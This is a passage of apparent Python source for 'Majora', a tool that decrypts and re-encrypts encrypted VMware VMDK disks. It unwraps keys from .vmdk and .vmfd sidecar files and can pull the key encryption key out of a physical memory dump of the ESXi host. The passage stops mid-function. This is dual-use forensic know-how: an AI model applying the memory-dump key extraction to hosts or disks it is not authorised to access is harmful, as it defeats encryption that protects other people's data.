############################################################
#
# Native imports
#
############################################################
import argparse
import base64
import binascii
import datetime
import os
import pathlib
import sys
import tempfile
import time 
import urllib.parse as up



############################################################
#
# Python package imports
#
############################################################
# Requires `pip install pycryptodome`
from Crypto.Cipher import AES

# Requires `pip install cryptography`
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor

from typing import Callable

# Requires `pip install psutil`
import psutil 

############################################################
#
# "Constants"
#
############################################################
# Amount of bytes to read in a single read (when reading and searching
# large files, for example)
LARGE_FILE_READ_SIZE = (1 << 20)


# Size of the key encryption key (KEK) in bytes
KEK_SIZE_BYTES = 32


# The offset (in bytes) from the key ID at which the KEK can be found
KEY_ID_KEK_OFFSET = 48


# The encryption keys header to search for within a .vmdk file
VMDK_ENC_KEYS_HEADER = "encryptionKeys="


# The identifier used to split out sidecar key one's relevant keyline
SIDECAR_ONE_KEYLINE_IDENTIFIER = "type=key"


# The number of bytes in the encrypted key blob at the start of a
# VMFD sidecar file
VMFD_SIDECAR_ENCRYPTED_KEY_BLOB_READ_SIZE = (8192)


# The offset into the VMFD sidecar file where the encrypted
# data blob begins
VMFD_SIDECAR_ENCRYPTED_DATA_BLOB_OFFSET = (0x2000)


# The default XTS sector size, in bytes
XTS_SECTOR_SIZE_BYTES = (512)


# The offset to an identifier for somewhat validating our decryption of
# a sidecar's encrypted data blob as successful
SIDECAR_XTS_IDENTIFIER_OFFSET = (0x1000)


# The size (in bytes) of an identifier for somewhat validating our
# decryption of a sidecar's encrypted data blob as successful
SIDECAR_XTS_IDENTIFIER_SIZE = (16)


# The identifier for somewhat validating our decryption of a sidecar's
# encrypted data blob as successful
SIDECAR_XTS_IDENTIFIER = b"XTS-AES-256"


# The offset into a successfully decrypted sidecar's encrypted data blob
# at which the XTS data encryption key can be found
SIDECAR_XTS_KEY_OFFSET = (0x1015)


# The size (in bytes) of the data encryption key which can be found
# at offset `SIDECAR_XTS_KEY_OFFSET` from a a successfully decrypted
# sidecar's encrypted data blob
SIDECAR_XTS_KEY_SIZE = (64)


############################################################
#
# Argparse helpers
#
############################################################
def validate_filepath_is_readable(filepath: str):
    # Try and open the path as a readable file, excepting any
    # exceptions and instead raising argparse exceptions, if needed
    try:
        # Open the file to test the path
        with open(filepath, "r") as f:
            # On success, no action is needed
            pass
            
    # On failure to open the filepath as readable, we must raise
    # a detailed-enough exception
    except Exception as e:
        raise argparse.ArgumentTypeError(
            "'{}' does not represent a valid path to a readable file. "
            "Received '{}' upon attempting to open the file with read "
            "permissions.".format(filepath, e))
        
    return filepath
    
    
def validate_filepath_is_writable(filepath: str):
    # Try and open the path as a writable file, excepting any
    # exceptions and instead raising argparse exceptions, if needed
    try:
        # If the file exists, do not truncate it during validation
        if os.path.exists(filepath):
            # Open the file to test the path
            with open(filepath, "r+") as f:
                # On success, no action is needed
                pass

        # Otherwise, if the file does not exist, try and create it
        else:
            # Try to create and the file to test the path
            with open(filepath, "w+") as f:
                # On success, no action is needed
                pass

            
    # On failure to open the filepath as writable, we must raise
    # a detailed-enough exception
    except Exception as e:
        raise argparse.ArgumentTypeError(
            "'{}' does not represent a valid path to a writable file. "
            "Received '{}' upon attempting to open the file with write "
            "permissions.".format(filepath, e))
        
    return filepath
    
    
def validate_plausible_key_id_string(key_id: str):
    # Make a loose effort at validating the key ID
    # string is plausible, but since these strings
    # can vary, do not be overly stringent. To some 
    # degree, trust the user of Majora to not do anything
    # particularly silly.
    # 
    # With this in mind, even if we think the key ID string is invalid,
    # we will simply output a warning and validate it anyway
    if "vmware:key/fqid/" not in key_id:
        print_verbose(args, "Warning: '{}' does not appear to represent a "
              "Majora-compatible key ID string, as it is missing the "
              "'vmware:key/fqid/' identifier. Proceeding anyway...".format(
              key_id))
        
    return key_id.encode()
    
    
def validate_plausible_kek(kek: str):
    kek_bytes = b""
    
    # In the context of Majora, the KEK will always be a 64-byte
    # hex string (representative of 32 actual bytes), so, validate
    # this
    if 64 != len(kek):
        raise argparse.ArgumentTypeError(
            "'{}' is of inappropriate length (got '{}' bytes, should "
            "'64' bytes".format(kek, len(kek)))
        
    # Now, try and convert the string to hex
    try:
        kek_bytes = binascii.unhexlify(kek)
        
    except Exception as e:
        raise argparse.ArgumentTypeError(
            "'{}' does not represent a valid KEK. "
            "Received '{}' upon attempting to translate the supposed "
            "ascii hex string into bytes".format(kek, e))
                    
    return kek_bytes
    
    
# Top level argument parsing helper
def handle_argparse():
    # Set up parser
    parser = argparse.ArgumentParser(
        description="Majora: ESXI + VCSA + Encrypted VMDK decryptor/encryptor/key-extractor")
        
    # Create necessary argument groups
    required_args = parser.add_argument_group(
        "Required arguments")
    optional_args = parser.add_argument_group(
        "Optional arguments")
    command_args = parser.add_mutually_exclusive_group(required=True)
        
    # Add "command args" (this tells Majora whether an encrypt or decrypt
    # action was requested)
    command_args.add_argument("--decrypt",
        help="When provided, Majora will attempt to decrypt the supplied "
             "disk file (mutually exclusive with `--encrypt` and `--dry_run`).",
        action="store_true",
        default=False)
    command_args.add_argument("--encrypt",
        help="When provided, Majora will attempt to encrypt the supplied "
             "disk file (mutually exclusive with `--decrypt` and `--dry_run`).",
        action="store_true",
        default=False)
    command_args.add_argument("--dry_run",
        help="When provided, Majora will attempt to extract and print relevant keys, but "
             "will perform neither encryption nor decryption of the supplied disk file. ",
        action="store_true",
        default=False)
    
    # Add required arguments
    required_args.add_argument("--vmdk_path",
        help="The path (absolute or relative) to the readable \"*.vmdk\" "
             "file (not the \"*-flat.vmdk\" file) for the respective "
             "encrypted (or decrypted) disk.",
        type=validate_filepath_is_readable,
        required=True)
        
    required_args.add_argument("--disk_path",
        help="The path (absolute or relative) to the readable \"*-flat.vmdk\" "
             "disk file. Based on whether `--encrypt` or `--decrypt` is "
             "provided, Majora will either attempt to encrypt or decrypt "
             "this disk file.",
        type=validate_filepath_is_readable,
        required=True)
        
    required_args.add_argument("--vmfd_path",
        help="The path (absolute or relative) to the readable \"*.vmfd\" "
             "file for the respective encrypted (or decrypted) disk.",
        type=validate_filepath_is_readable,
        required=True)
        
    required_args.add_argument("--kek",
        help="The key encryption key (as a hex string) to be used for "
             "data encryption key extraction and decryption, ultimately "
             "required for performing the user-directed encryption (or "
             "decryption) operation on the user-supplied disk file. This "
             "argument is required unless `--key_id_string` and "
             "`--physmem_dump_path` are both provided.",
        type=validate_plausible_kek,
        required="--key_id_string" not in sys.argv)
    
    # Add optional arguments
    optional_args.add_argument("--physmem_dump_path",
        help="The optional path (absolute or relative) to a readable "
             "file containing a physical memory dump of the HOST (i.e., "
             "the ESXI system itself). By supplying this, if a user does "
             "not already have the respective encrypted virtual machine's "
             "key encryption key (KEK), Majora will attempt to locate and "
             "extract it from the physical memory dump (note: this will, of "
             "course, increase the total runtime of Majora, scaling linearly "
             "with the size of the physical memory dump. Also, note: when "
             "a physical memory dump is provided `--key_id_string` must "
             "also be provided to specify the key ID to extract. If a user "
             "does not know the key ID string, loose guidance on obtaining "
             "this is provided at the bottom of this file.",
        type=validate_filepath_is_readable,
        required="--key_id_string" in sys.argv)
        
    optional_args.add_argument("--key_id_string",
        help="The key id string for the respective key encryption key "
             "a user wishes to have Majora attempt to locate and "
             "extract, prior to encryption (or decryption) of the "
             "user-supplied disk file.",
        type=validate_plausible_key_id_string,
        required="--physmem_dump_path" in sys.argv)

    optional_args.add_argument("--max_bytes", "-m",
        help="Stop decryption (or encryption) after a certain amount of bytes",
        type=int,
        default=-1)

    optional_args.add_argument("--threads", "-t",
        help="Number of worker threads (default `1`)",
        type=int,
        default=1)

    optional_args.add_argument("--verbose", "-v",
        help="Enable verbose message output",
        action="store_true",
        default=False)
        
    optional_args.add_argument("--outfile", "-o",
        help="An optional path for which the supplied disk will be "
             "either encrypted or decrypted into (depending on whether "
             "`--encrypt` or `--decrypt` is supplied, respectively). "
             "If not provided, the result will be output to a file "
             "named `encrypted_<timestamp>.vmdk` or "
             "`decrypted_<timestamp>.vmdk`, respectively. If provided, "
             "the path must lead to a writable location (if the file "
             "already exists, it will be truncated and overwritten). ",
        type=validate_filepath_is_writable)
            
    return parser
    

############################################################
#
# Utility functions
#
############################################################
# Print helper which allows a verbose flag to dictate when to print
# (or not to print) a "practically verbose" message
def print_verbose(args: argparse.Namespace, message: str):
    # If verbose is specified, print the message (otherwise,
    # do nothing)
    if args.verbose:
        print(message)


# Find the first instance of `bytestring` in the file referenced
# by `filename`, beginning at offset `start`, returning said index
# (when found) or `-1` (when not found)
def find_in_large_file(filename: str, bytestring: bytes, start: int = 0):
    # Open the (presumably large) file and perform a "sliding window" search
    with open(filename, 'rb') as f:
        filesize = os.path.getsize(filename)
        print_verbose(args, "Searching file '{}' of size '{}' for byte string '{}'".format(
            filename, filesize, bytestring))

        # Allow searches from an offset
        if start > 0:
            f.seek(start)
            
        # Compute the minimum required overlap 
        # (i.e., the "window" size)
        overlap = len(bytestring) - 1
        
        # Continue searching through the file
        while True:
            # "Slide the window"
            if (f.tell() >= overlap and f.tell() < filesize):
                f.seek(f.tell() - overlap)
                
            # Read from the file
            buffer = f.read(LARGE_FILE_READ_SIZE)
            
            # If there is data left in the file
            if 0 != len(buffer):
                pos = buffer.find(bytestring)
                
                # Terminate early upon locating the first
                # instance of `bytestring` in the file
                # referenced by `filename`, returning the absolute
                # file index (i.e., the byte offset)
                if pos >= 0:
                    return (f.tell() - (len(buffer) - pos))
                
            # Otherwise, we are done searching
            else:
                break

    # Return 
    return -1
    
    
# A helper function to read `length` bytes from a file with filename 
# `filename`, beginning at offset `offset
def read_bytes_from_file(filename: str, length: int, offset: int):
    extracted_bytes = b""
    
    # Open the (presumably large) file for reading bytes
    with open(filename, 'rb') as f:
        f.seek(offset)
        extracted_bytes = f.read(length)

    # Return 
    return extracted_bytes
    

############################################################
#
# "Main" helper functions
#
############################################################
# Extract the KEK (either from direct user input or by
# searching a user-supplied memory dump)
def extract_kek(args: argparse.Namespace):
    kek = b""
    
    # If the KEK was supplied verbatim, just use it
    if None != args.kek:
        kek = args.kek
        print_verbose(args,
            "User-supplied a KEK of '{}'".format(binascii.hexlify(kek)))
        
    # Otherwise, we must attempt to extract the kek, but
    # first validate required arguments are present for this
    # extraction
    elif ((None is args.key_id_string) or (None is args.physmem_dump_path)):
        raise Exception(
            "Cannot extract the required KEK without the required "
            "`--key_id_string` and `--physmem_dump_path` arguments. ")
            
    # If a key encryption key (KEK) was not provided, but 
    # a host-memory dump file and key ID string were provided, search for
    # the KEK manually
    else:
        print_verbose(args,
            "Attempting to locate the KEK for the key with "
            "key ID '{}' in the physical memory dump located at '{}'".format(
                args.key_id_string,
                args.physmem_dump_path))
                
        # Try and find the key ID
        key_id_index = find_in_large_file(
            args.physmem_dump_path,
            args.key_id_string)     
           
        # If a key ID was not found, output some debug
        if -1 == key_id_index:
            print_verbose(args,
                "Failed to locate the KEK for the key with "
                "key ID '{}' in the physical memory dump located at '{}'".format(
                    args.key_id_string,
                    args.physmem_dump_path))
                    
        # Otherwise, extract the key
        else:
            print_verbose(args,
                "Found key ID of '{}' at offset '{}' in the physical memory "
                "dump located at '{}'".format(
                    args.key_id_string,
                    key_id_index,
                    args.physmem_dump_path))
                    
            # Extract the key, using the known offset from the key ID
            kek = read_bytes_from_file(
                args.physmem_dump_path,
                KEK_SIZE_BYTES,
                key_id_index + KEY_ID_KEK_OFFSET)
        
    print_verbose(args, "Obtained a KEK of '{}' ('{}' bytes)".format(
        binascii.hexlify(kek).decode(),
        KEK_SIZE_BYTES))
        
    return kek    
    
    
# Unquote a string (or byte string) and return it, raising
# Exceptions and printing some debug to be "pretty"
def pretty_unquote(args: argparse.Namespace, quoted_string):    
    print_verbose(args, "Attempting to 'unquote' the string '{}'...".format(
        quoted_string))
        
    # Unquote the string
    unquoted_string = up.unquote(quoted_string)
    
    print_verbose(args, "Obtained unquoted string of '{}'".format(
        unquoted_string))
        
    return unquoted_string
    
    
# Base 64 decode a byte string and return it, raising
# Exceptions and printing some debug to be "pretty"
def pretty_b64_decode(args: argparse.Namespace, encoded_string):
    print_verbose(args, "Attempting to base 64 decode the bytestring '{}'...".format(
        encoded_string))
        
    # Unquote the string
    decoded_string = base64.b64decode(encoded_string)
    
    print_verbose(args, "Obtained decoded string of '{}'".format(
        decoded_string))
        
    return decoded_string
    
    
# Perform a lone AES, CBC encryption
def do_aes_cbc_encrypt(args, key: bytes, iv: bytes, plaintext: bytes):
    # Pretty print
    print_verbose(args, "Performing AES CBC encryption on plaintext "
        "of length '{}' with key '{}' of length '{}' and IV '{}' of "
        "length '{}'...".format(
            len(plaintext),
            key, len(key),
            iv, len(iv)))
    
    # Do encrypt
    cryptor = AES.new(key, AES.MODE_CBC, iv)
    ciphertext = cryptor.encrypt(plaintext)
    
    return ciphertext
    
    
# Perform a lone AES, CBC decryption
def do_aes_cbc_decrypt(args, key: bytes, iv: bytes, ciphertext: bytes):
    # Pretty print
    print_verbose(args, "Performing AES CBC decryption on ciphertext "
        "of length '{}' with key '{}' of length '{}' and IV '{}' of "
        "length '{}'...".format(
            len(ciphertext),
            key, len(key),
            iv, len(iv)))
    
    # Do decrypt
    cryptor = AES.new(key, AES.MODE_CBC, iv)
    plaintext = cryptor.decrypt(ciphertext)
    
    return plaintext
    

# Perform a lone AES, XTS encryption
def do_aes_xts_encrypt(args, key: bytes, tweak: bytes, plaintext: bytes):
    
    # Do encrypt
    cipher = Cipher(algorithms.AES(key), modes.XTS(tweak))
    cryptor = cipher.encryptor()
    ciphertext = cryptor.update(plaintext) + cryptor.finalize()
    
    return ciphertext


# Perform a lone AES, XTS decryption
def do_aes_xts_decrypt(args, key: bytes, tweak: bytes, ciphertext: bytes):
    
    # Do decrypt
    cipher = Cipher(algorithms.AES(key), modes.XTS(tweak))
    cryptor = cipher.decryptor()
    plaintext = cryptor.update(ciphertext) + cryptor.finalize()
    
    return plaintext


def _get_ranges(total_bytes: int, sector_size: int, threads: int):
    """Return (start_sector, byte_offset, byte_length) ranges."""
    total_sectors = (total_bytes + sector_size - 1) // sector_size
    workers = min(threads, total_sectors)
    if workers == 0:
        return []

    sectors_per_worker = (total_sectors + workers - 1) // workers
    ranges = []

    for start_sector in range(0, total_sectors, sectors_per_worker):
        end_sector = min(start_sector + sectors_per_worker, total_sectors)
        offset = start_sector * sector_size
        length = min(total_bytes - offset, (end_sector - start_sector) * sector_size)
        ranges.append((start_sector, offset, length))

    return ranges


def _transform_range(
    data: bytes,
    start_sector: int,
    key: bytes,
    transform: Callable,
    args,
) -> bytes:
    """Transform consecutive XTS data units, preserving their sector tweaks."""
    sector_size = XTS_SECTOR_SIZE_BYTES

    for offset in range(0, len(data), sector_size):
        tweak = (start_sector + offset // sector_size).to_bytes(16, "little")
        data[offset:offset + sector_size] = transform(args, key, tweak, data[offset:offset + sector_size])

    return data


import multiprocessing as mp
from concurrent.futures import ProcessPoolExecutor
from multiprocessing import shared_memory

# Set separately in each worker by the pool initializer.
_worker_shm = None
_worker_key = None
_worker_transform = None
_worker_args = None


def _init_transform_worker(shm_name, key, transform, args):
    global _worker_shm, _worker_key, _worker_transform, _worker_args
    _worker_shm = shared_memory.SharedMemory(name=shm_name)
    _worker_key = key
    _worker_transform = transform
    _worker_args = args


def _transform_shared_range(start_sector, offset, length):
    # bytearray gives _transform_range a writable, independent range.
    data = bytearray(_worker_shm.buf[offset:offset + length])
    result = _transform_range(
        data, start_sector, _worker_key, _worker_transform, _worker_args
    )
    if len(result) != length:
        raise IOError(f"Transform returned {len(result)} bytes; expected {length}")

    _worker_shm.buf[offset:offset + length] = result

def _transform_file(
    args,
    key: bytes,
    input_path: str,
    output_path: str,
    transform: Callable,
    operation: str,
    max_bytes: int = -1,
    threads: int = 1,
    memory_budget_bytes: int | None = None,
):
    if threads < 1:
        raise ValueError("threads must be at least 1")

    sector_size = XTS_SECTOR_SIZE_BYTES
    file_size = os.path.getsize(input_path)
    total_bytes = file_size if max_bytes < 0 else min(file_size, max_bytes)

    if total_bytes == 0:
        open(output_path, "wb").close()
        return

    if total_bytes < 16:
        raise ValueError("XTS data must contain at least 16 bytes")

    ranges = _get_ranges(total_bytes, sector_size, threads)
    workers = min(threads, len(ranges))
    print_verbose(args, f"{operation}ing '{input_path}' into '{output_path}'")

    # "fork" is available on POSIX and avoids re-importing the program.
    # Use "spawn" where fork is unavailable; see note below.
    methods = mp.get_all_start_methods()
    context = mp.get_context("fork" if "fork" in methods else "spawn")

    shm = shared_memory.SharedMemory(create=True, size=total_bytes)
    try:
        with open(input_path, "rb") as infile:
            view = shm.buf[:total_bytes]
            try:
                remaining = total_bytes
                position = 0
                while remaining:
                    count = infile.readinto(view[position:position + remaining])
                    if not count:
                        raise IOError("Could not read expected input bytes")
                    position += count
                    remaining -= count
            finally:
                view.release()

        print_verbose(args, f"Using process pool with {workers} workers")
        start = time.monotonic()

        with ProcessPoolExecutor(
            max_workers=workers,
            mp_context=context,
            initializer=_init_transform_worker,
            initargs=(shm.name, key, transform, args),
        ) as pool:
            futures = [
                pool.submit(_transform_shared_range, start_sector, offset, length)
                for start_sector, offset, length in ranges
            ]
            # Calling result() propagates worker errors to the caller.
            for future in futures:
                future.result()

        print(f"{time.monotonic() - start:.6f} seconds")

        with open(output_path, "wb") as outfile:
            outfile.write(shm.buf[:total_bytes])

    finally:
        shm.close()
        shm.unlink()

    print_verbose(args, f"Done {operation.lower()}ing '{input_path}' into '{output_path}'")


def xts_encrypt_file(
    args,
    key: bytes,
    input_path: str,
    output_path: str,
    max_bytes: int = -1,
    threads: int = 1,
    memory_budget_bytes: int | None = None,
):
    _transform_file(
        args, key, input_path, output_path,
        do_aes_xts_encrypt, "Encrypt",
        max_bytes, threads, memory_budget_bytes,
    )


def xts_decrypt_file(
    args,
    key: bytes,
    input_path: str,
    output_path: str,
    max_bytes: int = -1,
    threads: int = 1,
    memory_budget_bytes: int | None = None,
):
    _transform_file(
        args, key, input_path, output_path,
        do_aes_xts_decrypt, "Decrypt",
        max_bytes, threads, memory_budget_bytes,
    )

    
# Use XTS encryption to encrypt one file into another
def xts_encrypt_file_legacy(
    args,
    key: bytes,
    input_path: str,
    output_path: str,
    max_bytes: int = -1,
    threads: int = 1):    
    encrypted_len = 0
    print_verbose(args, "Encrypting '{}' into '{}'".format(input_path, output_path))
    
    # Start at the first sector
    sector_number = 0
    tweak = b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    
    # Iteratively encrypt / write sectors to the outfile
    with open(input_path, "rb+") as infile:
        with open(output_path, "wb+") as outfile:
            # Iteratively encrypt, read, and write to our outfile
            # until we are finished
            while True:
                plaintext = infile.read(XTS_SECTOR_SIZE_BYTES)
                
                # Terminate early when done
                plaintext_len = len(plaintext)
                if 0 >= plaintext_len:
                    print_verbose(args, "Done encrypting '{}' into '{}'".format(input_path, output_path))
                    break 

                # Terminate early if a specific amount of bytes were requested and were
                # processed
                if max_bytes <= encrypted_len:
                    print_verbose(args, "Encrypted '{}' bytes (max '{}'). Stopping as requested...".format(encrypted_len, max_bytes))
                    break
                    
                # Translate the tweak into a byte string so it can be
                # used in our helper function
                tweak = sector_number.to_bytes(16, "little")
                
                # Do the actual XTS encryption
                ciphertext = do_aes_xts_encrypt(args, key, tweak, plaintext)
                
                # Write the ciphertext to the tempfile
                outfile.write(ciphertext)
                
                # Read the next sector
                sector_number += 1

                # Track total plaintext length processed
                encrypted_len += plaintext_len
    

# Use XTS decryption to decrypt one file into another
def xts_decrypt_file_legacy(
    args,
    key: bytes,
    input_path: str,
    output_path: str,
    max_bytes: int = -1,
    threads: int = 1):
    decrypted_len = 0
    print_verbose(args, "Decrypting '{}' into '{}'".format(input_path, output_path))
    
    # Start at the first sector
    sector_number = 0
    tweak = b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    
    # Iteratively decrypt / write sectors to the outfile
    with open(input_path, "rb+") as infile:
        with open(output_path, "wb+") as outfile:            
            # Iteratively decrypt, read, and write to our outfile
            # until we are finished
            while True:
                ciphertext = infile.read(XTS_SECTOR_SIZE_BYTES)
                
                # Terminate early when done
                ciphertext_len = len(ciphertext)
                if 0 >= ciphertext_len:
                    print_verbose(args, "Done decrypting '{}' into '{}'".format(input_path, output_path))
                    break 

                # Terminate early if a specific amount of bytes were requested and were
                # processed
                if max_bytes <= decrypted_len:
                    print_verbose(args, "Decrypted '{}' bytes (max '{}'). Stopping as requested...".format(decrypted_len, max_bytes))
                    break
                    
                # Translate the tweak into a byte string so it can be
                # used in our helper function
                tweak = sector_number.to_bytes(16, "little")
                
                # Do the actual XTS decryption
                plaintext = do_aes_xts_decrypt(args, key, tweak, ciphertext)
                
                # Write the plaintext to the tempfile
                outfile.write(plaintext)
                
                # Read the next sector
                sector_number += 1

                # Track total ciphertext length processed
                decrypted_len += ciphertext_len

    
# Extract the encrypted VMDK blob
def extract_encrypted_vmdk_blob(args: argparse.Namespace):
    encrypted_vmdk_blob = b""
    
    # Some parsing of the blob is needed before it can be decrypted.
    # Here, we use some helper variables to store intermediate states
    # for the sake of convenience and clarity.
    quoted_keyline = ""
    unquoted_keyline = ""
    decoded_keyline = ""
    print_verbose(args, "Searching for encrypted blob in vmdk file '{}'".format(args.vmdk_path))
    
    # Within the `.vmdk` file (not the `-flat.vmdk` file), one line
    # contains an encrypted (and encoded) blob. To obtain this blob,
    # we should open the file and iterate each line until we find the
    # appropriate line, which looks something like:
    # `encryptionKeys=<...>`
    with open(args.vmdk_path, "r") as f:
        # Iterate all lines
        for line in f:
            # Check for the `encryptionKeys=` header
            if VMDK_ENC_KEYS_HEADER in line:
                print_verbose(args, ""
                    "Found encoded, encrypted vmdk blob in '{}'".format(line))
                
                # Strip the header and grab the "quoted" keyline
                quoted_keyline = line.replace(VMDK_ENC_KEYS_HEADER, "")
    
    # Use a try/except block to mirror a "goto" behavior
    try:
        # The encrypted blob is "twice encoded" and once encrypted, so,
        # some parsing/handling is needed before obtaining the true encrypted
        # blob (first, urllib decoding, then base64 decoding)
        #
        # Unquote the keyline
        if 0 == len(quoted_keyline):
            raise Exception("Failed to find encrypted vmdk blob in '{}'...".format(
                    args.vmdk_path))
        unquoted_keyline = pretty_unquote(args, quoted_keyline)
            
        # If we still have data, we will proceed to base64 decoding
        if 0 == len(unquoted_keyline):
            raise Exception("No useful data remains in the unquoted keyline...")
        # First, extract the b64 string from the unquoted keyline (since other
        # metadata also exists in this keyline)
        # 
        # The below extracts data between the final `,` and the final `)`,
        # exclusively
        unquoted_keyline = unquoted_keyline[
                                unquoted_keyline.rfind(",") + 1:
                                unquoted_keyline.rfind(")") - 1]
        decoded_keyline = pretty_b64_decode(args, unquoted_keyline)
        
        # If we still have data, we have obtained the true "encrypted 
        # "vmdk blob"
        if 0 == len(decoded_keyline):
            raise Exception("No useful data remains in the decoded keyline...")
        encrypted_vmdk_blob = decoded_keyline
        
    # Print whatever exception message led to a failure
    except Exception as e:
        print(e)
        
    print_verbose(args, "Proceeding with an encrypted blob of '{}'".format(
        encrypted_vmdk_blob))
        
    return encrypted_vmdk_blob
    
    
# Extract the encrypted VMFD key blob
def extract_encrypted_vmfd_key_blob(args: argparse.Namespace):
    encrypted_vmfd_key_blob = b""
    
    # Some parsing of the blob is needed before it can be decrypted.
    # Here, we use some helper variables to store intermediate states
    # for the sake of convenience and clarity.
    quoted_keyblob = ""
    unquoted_keyblob = ""
    decoded_keyblob = ""
    print_verbose(args, "Searching for encrypted blob in sidecar file '{}'".format(args.vmfd_path))
    
    # The twice encoded, encrypted key blob exists in the first section
    # of the vmfd file, so, extract it
    with open(args.vmfd_path, "rb") as f:
        quoted_keyblob = f.read(VMFD_SIDECAR_ENCRYPTED_KEY_BLOB_READ_SIZE)
          
    # Use a try/except block to mirror a "goto" behavior
    try:
        # The encrypted blob is "twice encoded" and once encrypted, so,
        # some parsing/handling is needed before obtaining the true encrypted
        # blob (first, urllib decoding, then base64 decoding)
        #
        # Unquote the keyline
        if 0 == len(quoted_keyblob):
            raise Exception("Failed to find encrypted vmfd key blob in '{}'...".format(
                    args.vmfd_path))
        unquoted_keyblob = pretty_unquote(args, quoted_keyblob)
            
        # If we still have data, we will proceed to base64 decoding
        if 0 == len(unquoted_keyblob):
            raise Exception("No useful data remains in the unquoted key blob...")
        # First, extract the b64 string from the unquoted keyline (since other
        # metadata also exists in this keyline)
        # 
        # The below extracts data between the final `,` and the final `)`,
        # exclusively
        unquoted_keyblob = unquoted_keyblob[
                                unquoted_keyblob.rfind(",") + 1:
                                unquoted_keyblob.rfind(")") - 1]
        decoded_keyblob = pretty_b64_decode(args, unquoted_keyblob)
        
        # If we still have data, we have obtained the true "encrypted 
        # "vmfd key blob"
        if 0 == len(decoded_keyblob):
            raise Exception("No useful data remains in the decoded key blob...")
        encrypted_vmfd_key_blob = decoded_keyblob
        
    # Print whatever exception message led to a failure
    except Exception as e:
        print(e)
        
    print_verbose(args, "Proceeding with an encrypted key blob of '{}'".format(
        encrypted_vmfd_key_blob))
        
    return encrypted_vmfd_key_blob
    
    
def parse_sidecar_one_keystring(args: argparse.Namespace, sidecar_one_keystring: bytes):
    sidecar_one_key = b""
    sidecar_one_keyline = b""
    
    # Some parsing of keystring is needed. Here, we use some helper
    # variables to store intermediate states for the sake of
    # convenience and clarity.
    unquoted_keystring = ""
    split_keystring_list = list()
    encoded_sidecar_one_key = b""
    
    # First, unquote the keystring
    unquoted_keystring = pretty_unquote(args, sidecar_one_keystring)
    
    # Then, split the keystring by newline characters
    split_keystring_list = unquoted_keystring.split("\n")
    
    # Only the "type=key" field is needed
    for line in split_keystring_list:
        if SIDECAR_ONE_KEYLINE_IDENTIFIER in line:
            sidecar_one_keyline = line
            
    # Only if we located our keystring can we do anything useful
    if 0 != len(sidecar_one_keystring):
        # Once again, unquote the keystring
        sidecar_one_keyline = pretty_unquote(args, sidecar_one_keyline)
        
        # Now, strip the key from the unquoted string
        encoded_sidecar_one_key = sidecar_one_keyline[sidecar_one_keyline.rfind("key=") + len("key="):]
        
        # Finally, decode the encoded key
        sidecar_one_key = pretty_b64_decode(args, encoded_sidecar_one_key)
            
    return sidecar_one_key
    
    
def parse_sidecar_two_keystring(args: argparse.Namespace, sidecar_two_keystring: bytes):
    sidecar_two_key = b""
    
    # Some parsing of keystring is needed. Here, we use some helper
    # variables to store intermediate states for the sake of
    # convenience and clarity.
    unquoted_keystring = ""
    encoded_sidecar_two_key = b""
    
    # First, unquote the keystring
    unquoted_keystring = pretty_unquote(args, sidecar_two_keystring)
            
    # Only if we located our keystring can we do anything useful
    if 0 != len(unquoted_keystring):
        
        # Now, strip the key from the unquoted string and rip out the 
        # encoded XTS key, where, since we know the XTS key
        # is 64 bytes after decoding, and b64 encoding yields (n * (4 / 3)) bytes,
        # we only need the immediate 88 bytes 
        unquoted_keystring = unquoted_keystring[unquoted_keystring.rfind("key=") + len("key="):]
        encoded_sidecar_two_key = unquoted_keystring[:88]
        
        # Finally, decode the encoded key
        sidecar_two_key = pretty_b64_decode(args, encoded_sidecar_two_key)
            
    return sidecar_two_key
    

# Extract the first "side car" key. The logistics here are a bit
# tedious to explain, but, suffice to say the `.vmfd` file (i.e.,
# "sidecar") contains two relevant keys that are needed to ultimately
# extract the encrypted disk's true data encryption key. This helper
# function extracts the first of these keys
def extract_sidecar_key_one(args: argparse.Namespace, kek: bytes):
    sidecar_key_one = b""
    
    # First, we extract an encrypted blob from the encrypted disk's
    # corresponding VMDK file
    encrypted_vmdk_blob = extract_encrypted_vmdk_blob(args)
    if 0 == len(encrypted_vmdk_blob):
        raise Exception("Failed to find the encrypted vmdk blob. Cannot continue...")
        
    # Now, we decrypt the encrypted blob using the KEK
    # Note: The IV is simply the first 16 bytes of the encrypted blob
    decrypted_vmdk_blob = do_aes_cbc_decrypt(
        args,
        kek,
        encrypted_vmdk_blob[:16],
        encrypted_vmdk_blob[16:])
    if 0 == len(decrypted_vmdk_blob):
        raise Exception("Failed to decrypt the encrypted vmdk blob. Cannot continue...")
    print_verbose(args, "Obtained decrypted vmdk blob of '{}'".format(decrypted_vmdk_blob))
    
    # The decrypted blob will contain another keystring; here, we parse out
    # this keystring into the respective key
    sidecar_key_one = parse_sidecar_one_keystring(args, decrypted_vmdk_blob)
    if 0 == len(sidecar_key_one):
        raise Exception("Failed to obtain sidecar key one. Cannot continue...")
    print_verbose(args, "Obtained sidecar key one of '{}' ('{}' bytes)".format(
        sidecar_key_one.hex(),
        len(sidecar_key_one)))
    
    return sidecar_key_one
    
    
# Extract the second "side car" key. The logistics here are a bit
# tedious to explain, but, suffice to say the `.vmfd` file (i.e.,
# "sidecar") contains two relevant keys that are needed to ultimately
# extract the encrypted disk's true data encryption key. This helper
# function extracts the second of these keys
def extract_sidecar_key_two(args: argparse.Namespace, sidecar_key_one: bytes):
    sidecar_key_two = b""
    
    # The second "side car" key is contained within an encrypted key blob
    # found at the beginning of the `.vmfd` file, which must itself
    # be decrypted by the sidecar key one.
    #
    # First, we extract an encrypted key blob from the encrypted disk's
    # corresponding VMFD file
    encrypted_vmfd_key_blob = extract_encrypted_vmfd_key_blob(args)
    if 0 == len(encrypted_vmfd_key_blob):
        raise Exception("Failed to find the encrypted vmfd key blob. Cannot continue...")
        
    # Now, we decrypt the encrypted key blob using sidecar key one
    # Note: The IV is simply the first 16 bytes of the encrypted key blob and
    # the CBC key is only the first 32 bytes of the `sidecar_key_one` key
    decrypted_vmfd_blob = do_aes_cbc_decrypt(
        args,
        sidecar_key_one[:32],
        encrypted_vmfd_key_blob[:16],
        encrypted_vmfd_key_blob[16:])
    if 0 == len(decrypted_vmfd_blob):
        raise Exception("Failed to decrypt the encrypted vmfd key blob. Cannot continue...")
